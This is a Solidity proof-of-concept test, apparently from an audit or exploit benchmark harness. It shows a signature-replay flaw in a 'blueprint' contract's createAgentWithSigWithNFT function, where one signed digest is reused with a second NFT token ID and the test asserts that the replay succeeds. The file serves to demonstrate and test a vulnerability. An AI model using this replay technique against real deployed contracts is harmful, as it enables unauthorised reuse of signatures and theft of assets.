// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_225_L06_r1 is ExhibitHarness {
    function _setupNft(address signer) private returns (MockERC721 nft) {
        nft = new MockERC721();
        nft.mint(signer, 1);
        nft.mint(signer, 2);
        blueprint.setNFTContractAddress(address(nft));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        MockERC721 nft = _setupNft(signer);

        string memory base64Proposal = "proposal";
        string memory serverURL = "https://example.com";

        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, base64Proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // First execution with tokenId 1
        bytes32 req1 = blueprint.createAgentWithSigWithNFT(
            projectId, base64Proposal, workerAddress, serverURL, sig, 1
        );
        assertTrue(req1 != bytes32(0), "first execution failed");

        // Replay identical signature with tokenId 2
        bytes32 req2 = blueprint.createAgentWithSigWithNFT(
            projectId, base64Proposal, workerAddress, serverURL, sig, 2
        );
        assertTrue(req2 != bytes32(0), "replay with second tokenId did not succeed");
    }
}
